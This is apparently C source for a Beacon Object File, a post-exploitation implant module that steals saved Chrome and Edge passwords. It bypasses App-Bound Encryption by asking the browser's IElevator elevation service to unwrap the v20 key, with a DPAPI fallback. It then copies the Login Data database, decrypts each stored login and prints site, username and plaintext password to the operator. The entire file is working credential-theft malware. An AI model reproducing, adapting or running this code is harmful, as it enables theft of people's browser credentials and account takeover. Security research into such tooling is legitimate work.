/*
 * bof-dpapi-chrome-v20 [chrome|edge|all]
 *
 * Complete the Chrome/Edge v20 App-Bound Encryption chain.
 *
 * v20 values cannot be decrypted with the DPAPI key alone.  The browser stores
 * an "APPB" blob in Local State which only its elevation service
 * (elevation_service.exe, running as SYSTEM) can unwrap through the IElevator
 * COM interface.  This BOF:
 *
 *   1. loads os_crypt.encrypted_key (DPAPI, v10/v11)
 *   2. loads os_crypt.app_bound_encrypted_key (APPB, v20)
 *   3. asks IElevator::DecryptData to unwrap the app-bound key
 *   4. decrypts "v20" AES-256-GCM password blobs from Login Data
 *
 * If COM activation is refused (non-interactive session, service not
 * installed, patched browser) the DPAPI fallback is attempted and every
 * failure is reported with the HRESULT.  No key or password is printed on
 * error paths.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "cryptoh.h"
#include "sqlite.h"

#ifndef CRED_PACK_PROTECTED_CREDENTIALS
#define CRED_PACK_PROTECTED_CREDENTIALS 0x1
#endif

/* Chrome elevation service: {708860E0-F641-4611-8895-7D867DD3675B} */
static const GUID BOF_CLSID_ElevatorChrome =
    {0x708860E0,0xF641,0x4611,{0x88,0x95,0x7D,0x86,0x7D,0xD3,0x67,0x5B}};
/* Edge elevation service: {1FCBE96C-1697-43AF-9140-2897C7C69767} */
static const GUID BOF_CLSID_ElevatorEdge =
    {0x1FCBE96C,0x1697,0x43AF,{0x91,0x40,0x28,0x97,0xC7,0xC6,0x97,0x67}};
/* IElevator: {463ABECF-410D-407F-8AF5-0DF35A005CC8} */
static const GUID BOF_IID_IElevator =
    {0x463ABECF,0x410D,0x407F,{0x8A,0xF5,0x0D,0xF3,0x5A,0x00,0x5C,0xC8}};

typedef struct bof_ielevator bof_ielevator;
struct bof_ielevator {
    struct bof_ielevator_vtbl {
        HRESULT (STDMETHODCALLTYPE *QueryInterface)(bof_ielevator *, const GUID *, void **);
        ULONG   (STDMETHODCALLTYPE *AddRef)(bof_ielevator *);
        ULONG   (STDMETHODCALLTYPE *Release)(bof_ielevator *);
        HRESULT (STDMETHODCALLTYPE *RunRecoveryCRXElevated)(bof_ielevator *, const wchar_t *,
                    const wchar_t *, const wchar_t *, const wchar_t *, DWORD,
                    ULONG_PTR *);
        HRESULT (STDMETHODCALLTYPE *EncryptData)(bof_ielevator *, BSTR, BSTR *, DWORD *);
        HRESULT (STDMETHODCALLTYPE *DecryptData)(bof_ielevator *, BSTR, BSTR *, DWORD *);
    } *lpVtbl;
};

static int dpapi_unwrap(const unsigned char *in, int inlen,
                        unsigned char *out, int outcap)
{
    DATA_BLOB din, dout;
    int n;

    din.pbData = (BYTE *)in;
    din.cbData = (DWORD)inlen;
    bof_memzero(&dout, sizeof(dout));
    if (!CRYPT32$CryptUnprotectData(&din, NULL, NULL, NULL, NULL, 0, &dout))
        return -1;
    n = (int)dout.cbData;
    if (n > outcap) {
        KERNEL32$LocalFree(dout.pbData);
        return -1;
    }
    bof_memcpy(out, dout.pbData, n);
    bof_memzero(dout.pbData, dout.cbData);
    KERNEL32$LocalFree(dout.pbData);
    return n;
}

/* Pull "name":"value" out of Local State without a JSON parser. */
static int json_string(const char *json, const char *name, char *out, int outsz)
{
    char key[128];
    const char *p;
    int o = 0;

    out[0] = 0;
    bof_strncpy(key, "\"", sizeof(key));
    bof_strncat(key, name, sizeof(key) - bof_strlen(key) - 1);
    bof_strncat(key, "\"", sizeof(key) - bof_strlen(key) - 1);
    p = bof_strstr(json, key);
    if (!p) return -1;
    p += bof_strlen(key);
    while (*p == ' ' || *p == '\t' || *p == '\r' || *p == '\n') p++;
    if (*p != ':') return -1;
    p++;
    while (*p == ' ' || *p == '\t' || *p == '\r' || *p == '\n') p++;
    if (*p != '"') return -1;
    p++;
    while (*p && *p != '"' && o < outsz - 1) out[o++] = *p++;
    out[o] = 0;
    return o > 0 ? 0 : -1;
}

static int load_local_state(const char *path, char *v10b64, int v10cap,
                            char *v20b64, int v20cap)
{
    unsigned char *file = NULL;
    unsigned int size = 0;
    char *json;
    int r10, r20;

    if (bof_read_file(path, &file, &size) != 0) return -1;
    json = (char *)KERNEL32$VirtualAlloc(NULL, size + 1,
              MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!json) {
        KERNEL32$VirtualFree(file, 0, MEM_RELEASE);
        return -1;
    }
    bof_memcpy(json, file, size);
    json[size] = 0;
    v10b64[0] = v20b64[0] = 0;
    r10 = json_string(json, "encrypted_key", v10b64, v10cap);
    r20 = json_string(json, "app_bound_encrypted_key", v20b64, v20cap);
    KERNEL32$VirtualFree(json, 0, MEM_RELEASE);
    KERNEL32$VirtualFree(file, 0, MEM_RELEASE);
    return (r10 == 0 || r20 == 0) ? 0 : -1;
}

/* Ask the elevation service to unwrap the APPB blob.  Returns key bytes. */
static int elevator_unwrap(const GUID *clsid, const unsigned char *raw, int rawlen,
                           unsigned char *key, int keycap)
{
    bof_ielevator *el = NULL;
    HRESULT hr;
    BSTR inb = NULL, outb = NULL;
    DWORD lasterr = 0;
    char b64in[8192];
    int b64len, n = -1;
    wchar_t win[8192];
    ULONG outlen;

    if (rawlen <= 0 || rawlen > 4096) return -1;
    b64len = bof_b64_encode(raw, rawlen, b64in, sizeof(b64in));
    if (b64len <= 0) return -1;
    bof_a2w(b64in, win, 8192);
    win[8191] = 0;

    hr = OLE32$CoInitializeEx(NULL, 0x2 /* COINIT_APARTMENTTHREADED */);
    if (hr < 0 && hr != (HRESULT)0x80010106L) { /* RPC_E_CHANGED_MODE */
        bof_error_hresult("CoInitializeEx", hr,
                          "COM could not be initialised in this thread");
        return -1;
    }

    hr = OLE32$CoCreateInstance(clsid, NULL, 0x4 /* CLSCTX_LOCAL_SERVER */,
                                &BOF_IID_IElevator, (void **)&el);
    if (hr < 0 || !el) {
        bof_error_hresult("CoCreateInstance(IElevator)", hr,
                          "the browser elevation service is unavailable; run in the user's interactive session");
        goto out;
    }

    inb = OLEAUT32$SysAllocString(win);
    if (!inb) {
        bof_error_text("SysAllocString", "cannot allocate the ciphertext BSTR");
        goto out;
    }
    hr = el->lpVtbl->DecryptData(el, inb, &outb, &lasterr);
    if (hr < 0) {
        bof_error_hresult("IElevator::DecryptData", hr,
                          "the elevation service refused to unwrap the app-bound key");
        bof_error_num("service_error", (unsigned long long)lasterr);
        goto out;
    }
    if (!outb) {
        bof_error_text("IElevator::DecryptData", "empty plaintext returned");
        goto out;
    }

    outlen = OLEAUT32$SysStringLen(outb);
    {
        unsigned char tmp[4096];
        char aout[8192];
        int m;
        bof_w2a(outb, aout, sizeof(aout));
        /* The service returns base64; fall back to the raw UTF-16 bytes. */
        m = bof_b64_decode(aout, tmp, sizeof(tmp));
        if (m >= 32) {
            n = (m > keycap) ? keycap : m;
            bof_memcpy(key, tmp, n);
        } else if ((int)(outlen * 2) <= keycap) {
            bof_memcpy(key, outb, outlen * 2);
            n = (int)(outlen * 2);
        }
        bof_memzero(tmp, sizeof(tmp));
    }

out:
    if (outb) OLEAUT32$SysFreeString(outb);
    if (inb) OLEAUT32$SysFreeString(inb);
    if (el) el->lpVtbl->Release(el);
    OLE32$CoUninitialize();
    return n;
}

static void val_str(bof_sqlite_value *v, char *out, int outsz)
{
    out[0] = 0;
    if (!v || v->type != 3 || v->len <= 0) return;
    if (v->len >= outsz) {
        bof_memcpy(out, v->text, (unsigned int)outsz - 1);
        out[outsz - 1] = 0;
    } else {
        bof_memcpy(out, v->text, (unsigned int)v->len);
        out[v->len] = 0;
    }
}

typedef struct {
    unsigned char v10[64], v20[64];
    int v10len, v20len;
    int shown;
} v20_ctx;

static void print_password(const unsigned char *p, int n, v20_ctx *ctx)
{
    if (!p || n <= 0) {
        BeaconPrintf(CALLBACK_OUTPUT, "  password: <empty>\n");
        return;
    }
    if (n > 3 + 12 + 16 && p[0] == 'v' && p[1] == '2' && p[2] == '0') {
        unsigned char out[1024];
        int m;
        if (ctx->v20len < 32) {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "  password: <v20, app-bound key unavailable>\n");
            return;
        }
        m = bof_aes_gcm_decrypt(ctx->v20, ctx->v20len, p + 3, 12,
                                p + 15, n - 15 - 16, p + n - 16, 16,
                                out, sizeof(out));
        if (m >= 0) {
            char pw[1024];
            int i;
            if (m > (int)sizeof(pw) - 1) m = sizeof(pw) - 1;
            for (i = 0; i < m; i++) pw[i] = (char)out[i];
            pw[m] = 0;
            BeaconPrintf(CALLBACK_OUTPUT, "  password: %s\n", pw);
            bof_memzero(out, sizeof(out));
            bof_memzero(pw, sizeof(pw));
        } else {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "  password: <v20 AES-GCM authentication failed>\n");
        }
        return;
    }
    if (n > 3 + 12 + 16 && p[0] == 'v' && p[1] == '1' &&
        (p[2] == '0' || p[2] == '1')) {
        unsigned char out[1024];
        int m;
        if (ctx->v10len < 32) {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "  password: <v10, DPAPI key unavailable>\n");
            return;
        }
        m = bof_aes_gcm_decrypt(ctx->v10, ctx->v10len, p + 3, 12,
                                p + 15, n - 15 - 16, p + n - 16, 16,
                                out, sizeof(out));
        if (m >= 0) {
            char pw[1024];
            int i;
            if (m > (int)sizeof(pw) - 1) m = sizeof(pw) - 1;
            for (i = 0; i < m; i++) pw[i] = (char)out[i];
            pw[m] = 0;
            BeaconPrintf(CALLBACK_OUTPUT, "  password: %s\n", pw);
            bof_memzero(out, sizeof(out));
            bof_memzero(pw, sizeof(pw));
        } else {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "  password: <v10 AES-GCM authentication failed>\n");
        }
        return;
    }

    {
        DATA_BLOB in, out;
        in.pbData = (BYTE *)p;
        in.cbData = (DWORD)n;
        bof_memzero(&out, sizeof(out));
        if (CRYPT32$CryptUnprotectData(&in, NULL, NULL, NULL, NULL, 0, &out)) {
            if (out.cbData >= 2 && (out.cbData % 2) == 0) {
                wchar_t w[512];
                char pw[1024];
                int chars = (int)(out.cbData / 2);
                if (chars > 511) chars = 511;
                bof_memcpy(w, out.pbData, chars * 2);
                w[chars] = 0;
                bof_w2a(w, pw, sizeof(pw));
                BeaconPrintf(CALLBACK_OUTPUT, "  password: %s\n", pw);
                bof_memzero(pw, sizeof(pw));
            } else {
                BeaconPrintf(CALLBACK_OUTPUT,
                             "  password: <legacy blob, %lu bytes>\n",
                             (unsigned long)out.cbData);
            }
            bof_memzero(out.pbData, out.cbData);
            KERNEL32$LocalFree(out.pbData);
        } else {
            bof_error_win32("CryptUnprotectData(legacy value)",
                            KERNEL32$GetLastError(),
                            "neither v10/v20 nor DPAPI could decrypt this entry");
        }
    }
}

static int login_row(void *ctxp, int ncols, bof_sqlite_value *v)
{
    v20_ctx *ctx = (v20_ctx *)ctxp;
    char origin[512], user[256];

    if (ncols < 6) return 0;
    val_str(&v[0], origin, sizeof(origin));
    val_str(&v[3], user, sizeof(user));
    if (!origin[0] && !user[0]) return 0;
    if (v[5].type == 1 && v[5].i != 0) return 0;

    BeaconPrintf(CALLBACK_OUTPUT, "%s\n  user    : %s\n", origin, user);
    if (v[5].type == 4) print_password(v[5].blob, v[5].len, ctx);
    else BeaconPrintf(CALLBACK_OUTPUT, "  password: <none saved>\n");
    ctx->shown++;
    return 0;
}

static void dump_browser(const char *label, const char *dbpath,
                         const char *localstate, const GUID *clsid)
{
    char tmp[MAX_PATH + 64];
    char v10b64[8192], v20b64[8192];
    unsigned char raw[4096], key[64];
    int rawlen, keylen = -1, n;
    bof_sqlite_db sdb;
    unsigned int root;
    v20_ctx ctx;

    bof_memzero(&ctx, sizeof(ctx));

    BeaconPrintf(CALLBACK_OUTPUT, "\n=== %s ===\n", label);
    if (load_local_state(localstate, v10b64, sizeof(v10b64),
                         v20b64, sizeof(v20b64)) != 0) {
        bof_error_win32("read Local State", KERNEL32$GetLastError(),
                        "the browser profile may not exist for this user");
        bof_error_context("path", localstate);
        return;
    }

    if (v10b64[0]) {
        unsigned char tmpraw[4096];
        n = bof_b64_decode(v10b64, tmpraw, sizeof(tmpraw));
        if (n > 5 && bof_memcmp(tmpraw, "DPAPI", 5) == 0) {
            int k = dpapi_unwrap(tmpraw + 5, n - 5, ctx.v10, sizeof(ctx.v10));
            if (k >= 32) ctx.v10len = 32;
        }
        bof_memzero(tmpraw, sizeof(tmpraw));
    }

    if (v20b64[0]) {
        rawlen = bof_b64_decode(v20b64, raw, sizeof(raw));
        if (rawlen > 4 && bof_memcmp(raw, "APPB", 4) == 0) {
            unsigned char *payload = raw + 4;
            int plen = rawlen - 4;
            keylen = elevator_unwrap(clsid, payload, plen, key, sizeof(key));
            if (keylen < 32) {
                /* DPAPI fallback: some builds leave the APPB blob DPAPI-wrapped. */
                int k = dpapi_unwrap(payload, plen, key, sizeof(key));
                if (k >= 32) keylen = k;
            }
            if (keylen >= 32) {
                ctx.v20len = 32;
                bof_memcpy(ctx.v20, key, 32);
            }
        }
        bof_memzero(raw, sizeof(raw));
        bof_memzero(key, sizeof(key));
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[*] v10 key: %s, v20 app-bound key: %s\n",
                 ctx.v10len >= 32 ? "loaded" : "missing",
                 ctx.v20len >= 32 ? "loaded" : "missing");
    if (ctx.v20len < 32 && v20b64[0])
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[!] run bof-dpapi-chrome-v20 in the user's interactive session "
                     "so the elevation service can unwrap the key\n");

    KERNEL32$GetTempPathA(sizeof(tmp), tmp);
    bof_strncat(tmp, "bof_logindata_v20.db", sizeof(tmp) - bof_strlen(tmp) - 1);
    KERNEL32$DeleteFileA(tmp);

    if (!KERNEL32$CopyFileA(dbpath, tmp, FALSE)) {
        if (bof_sqlite_open(&sdb, dbpath) != 0) {
            bof_error_win32("open Login Data", KERNEL32$GetLastError(),
                            "copy and direct open both failed");
            bof_error_context("path", dbpath);
            bof_memzero(&ctx, sizeof(ctx));
            return;
        }
    } else if (bof_sqlite_open(&sdb, tmp) != 0) {
        bof_error_text("open Login Data", "the copied file is not a SQLite database");
        KERNEL32$DeleteFileA(tmp);
        bof_memzero(&ctx, sizeof(ctx));
        return;
    }

    root = bof_sqlite_table_root(&sdb, "logins");
    if (!root) {
        BeaconPrintf(CALLBACK_OUTPUT, "  no saved logins\n");
    } else {
        bof_sqlite_scan(&sdb, root, login_row, &ctx);
        BeaconPrintf(CALLBACK_OUTPUT, "\n  %d login(s)\n", ctx.shown);
    }
    bof_sqlite_close(&sdb);
    KERNEL32$DeleteFileA(tmp);
    bof_memzero(&ctx, sizeof(ctx));
}

void go(char *args, int alen)
{
    datap parser;
    char *mode = "";
    int mlen = 0;
    char db[MAX_PATH], ls[MAX_PATH];
    int do_chrome, do_edge;

    BeaconDataParse(&parser, args, alen);
    mode = BeaconDataExtract(&parser, &mlen);
    if (!mode) mode = "";

    do_chrome = (!mode[0] || bof_stricmp(mode, "chrome") == 0 ||
                 bof_stricmp(mode, "all") == 0);
    do_edge   = (!mode[0] || bof_stricmp(mode, "edge") == 0 ||
                 bof_stricmp(mode, "all") == 0);
    if (!do_chrome && !do_edge) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: dpapi-chrome-v20 [chrome|edge|all]\n");
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ Chrome v20 app-bound credentials ================\n");

    if (do_chrome) {
        db[0] = ls[0] = 0;
        if (KERNEL32$ExpandEnvironmentStringsA(
                "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Login Data",
                db, sizeof(db)) &&
            KERNEL32$ExpandEnvironmentStringsA(
                "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Local State",
                ls, sizeof(ls)))
            dump_browser("Chrome", db, ls, &BOF_CLSID_ElevatorChrome);
    }
    if (do_edge) {
        db[0] = ls[0] = 0;
        if (KERNEL32$ExpandEnvironmentStringsA(
                "%LOCALAPPDATA%\\Microsoft\\Edge\\User Data\\Default\\Login Data",
                db, sizeof(db)) &&
            KERNEL32$ExpandEnvironmentStringsA(
                "%LOCALAPPDATA%\\Microsoft\\Edge\\User Data\\Local State",
                ls, sizeof(ls)))
            dump_browser("Edge", db, ls, &BOF_CLSID_ElevatorEdge);
    }
}
